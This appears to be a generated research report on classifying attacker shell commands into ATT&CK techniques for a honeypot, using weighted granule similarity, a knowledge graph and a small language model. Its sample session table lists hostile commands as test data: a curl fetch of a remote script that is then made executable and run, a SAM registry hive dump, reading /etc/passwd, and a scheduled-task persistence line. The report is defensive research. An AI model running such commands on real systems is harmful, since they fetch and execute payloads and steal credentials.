# Task 3.3 — Granular + Knowledge-Graph Reasoning

Generated: 2026-10-08T21:08:48.327414+00:00
Reference: `behavior_table.csv` **TRAIN split only** (1,462 records,
700 granules) · KG: Task 1.1 artifacts · Reasoner: **stub**

## Why nearest-granule, not exact lookup

Phase 2 granules are equivalence classes under **exact** attribute equality. A live command
whose 9-attribute vector never occurs in the corpus matches **no** granule and yields **zero
candidates** — the pipeline goes silent exactly when an unseen attacker shows up. The fix is
the fuzzy generalisation of indiscernibility: **weighted attribute agreement**

    sim(x, g) = sum(w_a for a where x[a] == key(g)[a]) / sum(w_a)

with weights from the Task 2.4 drop-one significance, so similarity follows the attributes the
data says discriminate. Membership is the fuzzy-rough **possibility** (max-product composition):

    mu(t) = max over g of [ sim(x, g) * (n_t(g) / |g|) ]

## Held-out evaluation (frozen TEST split, n = 416)

Granules are built from TRAIN only. Scoring the corpus that built them would be circular — a
record's own granule trivially contains its label, which is exactly the memorisation failure
mode Task 2.1 identified.

**Baselines:** random over the 344 techniques present in train gives top-1 =
0.29%; always answering the majority class (`T1112`) gives
top-1 = 4.33%.

### Sensitivity to the similarity floor

The similarity floor is the one free parameter that sets how wide the neighbourhood is. Rather
than pick a value and defend it after the fact, all of them are reported.

| sim floor | top-1 | top-3 | top-5 | true TTP in candidate set | `certain` | mean candidate set |
|---|---|---|---|---|---|---|
| 0.50 | 12.7% | 21.6% | 28.1% | **57.5%** | 13.0% | 31.3 |
| 0.60 | 12.7% | 21.9% | 28.1% | **56.7%** | 13.0% | 30.6 |
| 0.70 | 13.0% | 22.6% | 29.1% | **53.1%** | 13.0% | 26.1 |
| 0.80 | 13.9% | 24.0% | 28.1% | **45.2%** | 13.0% | 14.6 |
| 0.90 | 16.3% | 24.3% | 28.4% | **32.7%** | 13.0% | 4.9 |

The trade is explicit: a **higher floor** sharpens the candidate set (fewer candidates, more
`certain` verdicts) but risks losing the true TTP; a **lower floor** keeps recall but widens the
boundary until the verdict stops being useful. The default of 0.5 is the recall-favouring end —
appropriate for a deception system, where losing the right hypothesis is worse than carrying a
few extra ones.

### The metric that matters here

The granular layer is **not** a single-label classifier and should not be judged as one. Its job
is to *not lose the right answer* while stating its uncertainty. So the headline number is
**true TTP inside the candidate set (upper)** — at the default floor that is
**57.5%**, against a random baseline of about
9.1% for a candidate set of the same average size.
Top-1 accuracy is reported for completeness, not as the goal.

## Attribute weights (from drop-one gamma loss)

| attribute | weight |
|---|---|
| `binary_family` | 0.2456 |
| `arg_count_bucket` | 0.1293 |
| `command_length_bucket` | 0.1067 |
| `executor` | 0.1033 |
| `elevation_required` | 0.0992 |
| `has_path` | 0.0910 |
| `has_network` | 0.0848 |
| `has_pipe_or_redirect` | 0.0561 |
| `platform_group` | 0.0547 |

## Two design decisions that changed the results

**1. Max-product composition, not averaging.** The first implementation took the
similarity-weighted *average* of per-granule memberships. With 344 candidate techniques that
spreads the mass thin — every command scored mu ~0.1-0.3 and was labelled "ambiguous", so the
layer discriminated nothing. The standard fuzzy-rough possibility reads the *strongest single
piece of evidence* instead of a consensus of weak ones. The averaged view is still computed
and reported as `consensus`.

**2. Singleton granules are excluded from the evidence pool.** A granule of size 1 has purity
1.0 *by definition*, so a singleton fingerprint yields a spurious mu = 1.0 and a bogus
"certain" verdict. Granules with fewer than 2 records are therefore not eligible as evidence,
and the `support` column reports the size of the granule behind each verdict.

## Illustrative session (sample fixture)

| session | command | verdict | mu | support | top TTP | #upper | candidates |
|---|---|---|---|---|---|---|---|
| s-001 | whoami | ambiguous | 0.747 | 5 | T1055.009 | 25 | T1055.009, T1552.001, T1018, T1059.004 |
| s-001 | id | ambiguous | 0.747 | 5 | T1055.009 | 25 | T1055.009, T1552.001, T1018, T1059.004 |
| s-001 | uname -a | ambiguous | 0.691 | 2 | T1070.004 | 19 | T1070.004, T1082, T1552.001, T1018 |
| s-001 | cat /etc/passwd | ambiguous | 0.894 | 2 | T1201 | 18 | T1201, T1027.002, T1070.004, T1552.003 |
| s-001 | find / -name '*.conf' 2>/dev/null | ambiguous | 0.810 | 10 | T1552.001 | 22 | T1552.001, T1217, T1027.002, T1546.004 |
| s-001 | sudo -l | ambiguous | 0.837 | 4 | T1218.011 | 28 | T1218.011, T1489, T1220, T1219 |
| s-001 | curl -s http://198.51.100.9/p.sh -o /tmp/p.s | ambiguous | 0.717 | 3 | T1105 | 17 | T1105, T1027.002, T1059.004, T1048 |
| s-001 | chmod +x /tmp/p.sh && /tmp/p.sh | ambiguous | 0.837 | 2 | T1555 | 31 | T1555, T1027.004, T1059.004, T1070.003 |
| s-002 | whoami /priv | ambiguous | 0.747 | 2 | T1220 | 31 | T1220, T1069.002, T1057, T1082 |
| s-002 | net user /domain | ambiguous | 0.747 | 2 | T1220 | 31 | T1220, T1069.002, T1057, T1082 |
| s-002 | reg save HKLM\SAM sam.hiv | ambiguous | 0.578 | 3 | T1112 | 41 | T1112, T1082, T1489, T1546.010 |
| s-002 | schtasks /create /tn upd /tr calc.exe /sc da | ambiguous | 0.599 | 3 | T1112 | 26 | T1112, T1547.004, T1082, T1123 |

Totals: **0 certain**, **12 ambiguous**, **0 unknown** ·
**12 cross-goal ambiguous** (uncertain *and* spanning multiple ATT&CK tactics).

### Worked example — `whoami`

| granule | similarity | size | purity | key (first 4 attrs) |
|---|---|---|---|---|
| 135 | 0.867 | 2 | 0.5 | binary_family=discovery, platform_group=unix, executor=sh, elevation_required=False |
| 168 | 0.837 | 2 | 0.5 | binary_family=discovery, platform_group=windows, executor=command_prompt, elevation_required=False |
| 160 | 0.810 | 2 | 0.5 | binary_family=discovery, platform_group=multi, executor=sh, elevation_required=False |
| 53 | 0.747 | 5 | 1.0 | binary_family=empty, platform_group=unix, executor=sh, elevation_required=False |
| 48 | 0.704 | 5 | 0.2 | binary_family=discovery, platform_group=windows, executor=command_prompt, elevation_required=False |
| 192 | 0.691 | 2 | 0.5 | binary_family=other, platform_group=multi, executor=sh, elevation_required=False |

Memberships (top): T1055.009=0.747, T1552.001=0.659, T1018=0.433, T1059.004=0.433, T1057=0.419

Verdict **ambiguous** · support 5 · upper 25 · lower 0

## Synthetic sessions built from TEST rows

| true technique | commands | top-3 hits | recall |
|---|---|---|---|
| T1059.001 | 4 | 2 | 50% |
| T1003.001 | 3 | 1 | 33% |
| T1082 | 6 | 3 | 50% |

## Neuro-symbolic division of labour

- **Granular layer** supplies the *candidate set and its uncertainty* — which TTPs are
  possible, which are certain, how wide the boundary is, and how large the evidence granule was.
- **Knowledge graph** supplies *meaning*: the attacker goal (tactic) each candidate serves, the
  mitigations that apply, and the parent technique of any sub-technique.
- **Reasoner** (SLM or stub) supplies a *ranking*, constrained to the candidate set so it
  cannot invent techniques.

Fusion blends the granular membership with the model confidence (default 50/50). The default is
deliberately even because Phase 4 has not yet measured which side deserves more weight.

## SLM integration — measured, not assumed

The Bonsai server was run on **TIER B** (all 64 layers on GPU, 32k context, q8_0 KV, ~6.95 GiB).
TIER A (105k context) is **not** used: `-ngl 99 -c 105000` needs 12.36 GiB with f16 KV — or
9.15 GiB with q8_0 KV — against an 8 GiB card, so it OOMs. The launcher now defaults to TIER B.

One real ranking call (`scripts/28_slm_probe.py`), thinking disabled, `max_tokens = 512`:

| Field | Measured |
|---|---|
| Wall time for one command | **432 s** (~1.2 tok/s effective, incl. prompt processing) |
| Model load | 9.6 s |
| Prompt processing | ~6.5-7.6 tok/s |
| Token generation | ~3.9-4.0 tok/s |
| Result | valid JSON; top pick `T1105` at 0.95, matching the granular layer's own top candidate |

**This is the binding architectural constraint.** `max_tokens >= 16384` is a *ceiling*, not a
target — it exists because the model reasons before answering and that reasoning counts against
the output budget. At ~7 minutes per command the SLM cannot sit in the interactive path of a
live honeypot; it is an offline/batched component, and Phase 4 must measure its latency as a
first-class metric rather than discover it during evaluation.

## Notes

- Memberships are exact `Fraction`s internally; floats appear only in the report.
- Verdicts: `certain` if some TTP reaches mu >= 0.9, `ambiguous` if
  candidates exist but none do, `unknown` if no eligible granule clears the 0.5 similarity floor.
- A `cross_goal` verdict is the interesting case: the evidence is uncertain *and* the candidates
  serve different attacker goals, so a single-label classifier must guess.
